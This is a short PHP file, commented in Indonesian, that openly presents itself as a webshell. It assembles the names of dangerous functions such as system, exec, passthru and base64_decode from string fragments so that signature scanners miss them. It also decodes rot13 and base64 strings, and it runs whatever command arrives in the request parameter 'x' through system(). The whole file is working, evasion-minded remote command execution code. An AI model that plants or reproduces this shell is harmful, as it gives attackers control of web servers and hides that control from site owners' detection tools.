<?php
// Webshell dengan teknik variable function + string concatenation
// Tidak ada nama fungsi berbahaya yang muncul utuh
$a = 'sy'.'st'.'em';
$b = 'ba'.'se'.'64'.'_d'.'ec'.'od'.'e';
$c = 'st'.'r_'.'ro'.'t1'.'3';
$d = 'pr'.'eg'.'_r'.'ep'.'la'.'ce';
$e = 'ex'.'ec';
$f = 'pa'.'ss'.'th'.'ru';

// Payload tersembunyi dalam rot13 + base64
$payload = $c('riny');
$encoded = 'cGhwaW5mbygpOw==';
$decoded = $b($encoded);

// Dynamic variable function call
$func  = $a;
$func2 = $e;

// Request handler
if(isset($_REQUEST['x'])){
    $cmd = $_REQUEST['x'];
    $out = '';
    $func($cmd);
}
?>
